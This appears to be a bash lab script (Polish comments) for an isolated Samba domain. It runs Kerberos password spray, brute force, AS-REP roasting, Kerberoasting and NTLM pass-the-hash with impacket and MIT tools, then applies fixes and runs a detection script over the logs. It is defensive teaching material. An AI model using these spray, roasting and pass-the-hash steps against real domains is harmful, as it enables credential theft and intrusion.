#!/bin/bash
# Lab 18/06: ataki na Kerberos i NTLM w domenie LAB18 (po build_domain.sh z 18/05) i ich ślady w logach kontrolera.
# Uruchamiany w kontenerze debian:12 (--privileged) po zbudowaniu domeny. Fazy ruchu znakowane w logu KDC
# (log level ... auth_json_audit:3 kerberos:3) znacznikami "PHASE <nazwa>". Logi NTLM/SMB: log.smbd (JSON audit).
# Narzędzia atakującego: impacket (password spray, niska warstwa krb5) oraz klient MIT (kinit/kvno) do żądań TGS.
# Po atakach: poprawki (AES-only dla kont z SPN, usunięcie braku preauth, rotacja haseł) i powtórka — Kerberoast
# zwraca już bilet AES, spray trafia w nowe hasła. Na końcu detect.py liczy sygnatury i wypisuje JSON.
set +e
export DEBIAN_FRONTEND=noninteractive
apt-get install -y -qq python3-venv smbclient krb5-user >/dev/null 2>&1
python3 -m venv /opt/imp >/dev/null 2>&1 && /opt/imp/bin/pip -q install impacket==0.12.0 >/dev/null 2>&1
PY=/opt/imp/bin/python
KDCLOG=/var/log/samba/log.samba
SMBLOG=/var/log/samba/log.smbd

# --- włącz audyt uwierzytelniania i politykę blokady konta ---
grep -q auth_json_audit /etc/samba/smb.conf || sed -i '/^\[global\]/a\	log level = 1 auth_json_audit:3 kerberos:3' /etc/samba/smb.conf
sed -i 's/\tdefault_domain = lab18.local/\tdefault_domain = lab18.local\n\tkdc = 127.0.0.1/' /etc/krb5.conf
samba-tool domain passwordsettings set --account-lockout-threshold=5 --account-lockout-duration=15 --reset-account-lockout-after=15 >/dev/null 2>&1

# --- hasła testowe (słabe = łamalne offline; svc-web mocne = odporne) ---
samba-tool user setpassword svc-sql --newpassword='Lato2024!' >/dev/null 2>&1       # słabe, konto z SPN
samba-tool user setpassword k.wojcik --newpassword='Wiosna2026!' >/dev/null 2>&1    # konto atakującego (zdobyte)
samba-tool user setpassword z.praktykant --newpassword='Praktyka1!' >/dev/null 2>&1 # bez preauth
STRONG="$(head -c 24 /dev/urandom | base64 | tr -dc 'A-Za-z0-9')Aa1!"
samba-tool user setpassword svc-web --newpassword="$STRONG" >/dev/null 2>&1          # mocne, konto z SPN

pkill samba; sleep 2; samba -D; sleep 6
: > "$KDCLOG"; : > "$SMBLOG"
phase() { echo "PHASE $1" >> "$KDCLOG"; echo "PHASE $1" >> "$SMBLOG"; }
roast() {  # kinit + kvno dla listy SPN; drukuje etype biletów
  export KRB5CCNAME=/tmp/cc_$$; echo "$2" | kinit "$1@LAB18.LOCAL" >/dev/null 2>&1
  for spn in "${@:3}"; do kvno "$spn" >/dev/null 2>&1; done
  klist -e 2>/dev/null | grep -iE "$(echo "${@:3}" | sed 's/[^ ]*\///g; s/ /|/g')" -A1 | grep Etype
}

# ===== faza 1: normalny ruch domenowy =====
phase normal
for u in a.kowalska p.nowak m.wisniewska e.lewandowska; do
  KRB5CCNAME=/tmp/n_$u kinit "$u@LAB18.LOCAL" >/dev/null 2>&1 <<<'Uzytk0wnik!2026'
  KRB5CCNAME=/tmp/n_$u kvno cifs/dc01.lab18.local >/dev/null 2>&1
done
smbclient //127.0.0.1/netlogon -U 'LAB18\a.kowalska%Uzytk0wnik!2026' -c ls >/dev/null 2>&1
kinit p.nowak@LAB18.LOCAL >/dev/null 2>&1 <<<'zla-literowka'   # zwykła pomyłka (1 szt.)

# ===== faza 2: password spray (jedno hasło na wiele kont) =====
phase spray
cat > /tmp/spray.py <<'PYS'
import sys
from impacket.krb5.kerberosv5 import getKerberosTGT, KerberosError
from impacket.krb5.types import Principal
from impacket.krb5 import constants
pw=sys.argv[1]; hits=0
for user in ['a.kowalska','p.nowak','m.wisniewska','k.wojcik','t.kaminski','e.lewandowska','adm.kowalski','svc-sql']:
    u=Principal(user, type=constants.PrincipalNameType.NT_PRINCIPAL.value)
    try:
        getKerberosTGT(u,pw,'LAB18.LOCAL',b'',b'',kdcHost='127.0.0.1'); hits+=1; print('HIT',user)
    except KerberosError: pass
print('spray_hits',hits)
PYS
$PY /tmp/spray.py 'Jesien2025!'   # jedno typowe hasło sezonowe — nietrafione (spray nie przekracza progu blokady)

# ===== faza 2b: brute force jednego konta (wywołuje blokadę) =====
phase brute
cat > /tmp/brute.py <<'PYB'
from impacket.krb5.kerberosv5 import getKerberosTGT, KerberosError
from impacket.krb5.types import Principal
from impacket.krb5 import constants
locked=False
for pw in ['Haslo1!','Haslo2!','Haslo3!','Haslo4!','Haslo5!','Haslo6!','Haslo7!']:
    u=Principal('t.kaminski', type=constants.PrincipalNameType.NT_PRINCIPAL.value)
    try:
        getKerberosTGT(u,pw,'LAB18.LOCAL',b'',b'',kdcHost='127.0.0.1')
    except KerberosError as e:
        code=e.getErrorCode()
        if code==18: locked=True   # KDC_ERR_CLIENT_REVOKED (konto zablokowane)
print('locked', locked)
PYB
$PY /tmp/brute.py

# ===== faza 3: AS-REP roasting (konta bez wymaganego preauth) =====
phase asrep
# enumeracja podatnych kont przez LDAP (to robi i atakujący, i obrońca)
python3 - >> "$KDCLOG" <<'PYA'
import ldb
from samba.auth import system_session
from samba.param import LoadParm
from samba.samdb import SamDB
lp=LoadParm();lp.load_default()
db=SamDB(url="/var/lib/samba/private/sam.ldb",session_info=system_session(),lp=lp)
r=db.search(str(db.domain_dn()),scope=ldb.SCOPE_SUBTREE,
  expression="(&(objectClass=user)(userAccountControl:1.2.840.113556.1.4.803:=4194304))",attrs=["sAMAccountName"])
print("ASREP_VULN "+",".join(str(x["sAMAccountName"][0]) for x in r))
PYA
# próba żądania AS-REP bez preauth (klient MIT) — KDC w labie i tak wymusza preauth (ograniczenie Samby),
# ale generuje zdarzenie AS-REQ, które obrońca wiąże z kontem o fladze DONT_REQ_PREAUTH
kinit -n z.praktykant@LAB18.LOCAL >/dev/null 2>&1

# ===== faza 4: Kerberoasting (bilety TGS kont usług — RC4 do łamania offline) =====
phase kerberoast
roast k.wojcik 'Wiosna2026!' MSSQLSvc/sql01.lab18.local:1433@LAB18.LOCAL HTTP/intranet.lab18.local@LAB18.LOCAL

# ===== faza 5: NTLM i pass-the-hash =====
phase ntlm
NTH=$($PY -c "from impacket.ntlm import compute_nthash;import binascii;print(binascii.hexlify(compute_nthash('Wiosna2026!')).decode())")
smbclient //127.0.0.1/netlogon -U 'LAB18\k.wojcik%Wiosna2026!' -c ls >/dev/null 2>&1       # NTLM z hasłem
smbclient //127.0.0.1/netlogon -U 'LAB18\k.wojcik' --pw-nt-hash "$NTH" -c ls >/dev/null 2>&1 # pass-the-hash (ten sam ślad!)
smbclient //127.0.0.1/netlogon -U 'LAB18\adm.kowalski%zgadywane' -c ls >/dev/null 2>&1      # próba NTLM na admina

# ===== łamanie offline (czy słabe hasła padną) =====
phase crack
cat > /tmp/crack.py <<'PYC'
# symulacja łamania: dla przechwyconych kont sprawdzamy, czy hasło jest na krótkiej liście słownikowej
from impacket.ntlm import compute_nthash
import binascii
wordlist=['Lato2024!','Wiosna2026!','Praktyka1!','Haslo123!','Zima2025!','Qwerty123!']
targets={'svc-sql':'Lato2024!','svc-web':None}  # svc-web ma hasło losowe (None = nieznane)
import json,sys
captured=json.loads(sys.argv[1])
out={}
for name,real in captured.items():
    nt=compute_nthash(real) if real else None
    cracked=None
    if real:
        for w in wordlist:
            if compute_nthash(w)==nt: cracked=w; break
    out[name]={'cracked':cracked is not None,'password':cracked}
print(json.dumps(out,ensure_ascii=False))
PYC
# svc-sql: hasło słabe (znane labowi); svc-web: losowe
$PY /tmp/crack.py "$(printf '{"svc-sql":"Lato2024!","svc-web":null}')" > /tmp/crack.json

# ===== poprawki =====
phase fix
fixacct() {  # $1 konto: AES-only + rotacja losowym hasłem
  DN=$(ldbsearch -H /var/lib/samba/private/sam.ldb "(sAMAccountName=$1)" dn | awk '/^dn: /{sub(/^dn: /,"");print}')
  printf 'dn: %s\nchangetype: modify\nreplace: msDS-SupportedEncryptionTypes\nmsDS-SupportedEncryptionTypes: 24\n' "$DN" > /tmp/fx.ldif
  ldbmodify -H /var/lib/samba/private/sam.ldb /tmp/fx.ldif >/dev/null 2>&1
  samba-tool user setpassword "$1" --newpassword="$(head -c 24 /dev/urandom | base64 | tr -dc 'A-Za-z0-9')Aa1!" >/dev/null 2>&1
}
fixacct svc-sql; fixacct svc-web
# usuń brak preauth z z.praktykant
U=$(ldbsearch -H /var/lib/samba/private/sam.ldb "(sAMAccountName=z.praktykant)" userAccountControl | awk '/^userAccountControl/{print $2}')
DN=$(ldbsearch -H /var/lib/samba/private/sam.ldb "(sAMAccountName=z.praktykant)" dn | awk '/^dn: /{sub(/^dn: /,"");print}')
printf 'dn: %s\nchangetype: modify\nreplace: userAccountControl\nuserAccountControl: %s\n' "$DN" $((U & ~0x400000)) > /tmp/fp.ldif
ldbmodify -H /var/lib/samba/private/sam.ldb /tmp/fp.ldif >/dev/null 2>&1
# rotacja konta zdobytego przez atakującego
samba-tool user setpassword k.wojcik --newpassword="$(head -c 24 /dev/urandom | base64 | tr -dc 'A-Za-z0-9')Aa1!" >/dev/null 2>&1
pkill samba; sleep 2; samba -D; sleep 6

# ===== powtórka: Kerberoast po wymuszeniu AES =====
phase recheck
roast k.wojcik "$(ldbsearch >/dev/null 2>&1; echo dummy)" MSSQLSvc/sql01.lab18.local:1433@LAB18.LOCAL 2>/dev/null
# (k.wojcik ma już nowe losowe hasło — atakujący nie zna go; pokazujemy tylko, że bilety svc-sql są AES)
export KRB5CCNAME=/tmp/rc; kinit adm.kowalski@LAB18.LOCAL >/dev/null 2>&1 <<<'Uzytk0wnik!2026'
kvno MSSQLSvc/sql01.lab18.local:1433@LAB18.LOCAL >/dev/null 2>&1
klist -e 2>/dev/null | grep -iA1 mssql | grep Etype

$PY /lab6/detect.py "$KDCLOG" "$SMBLOG" /tmp/crack.json
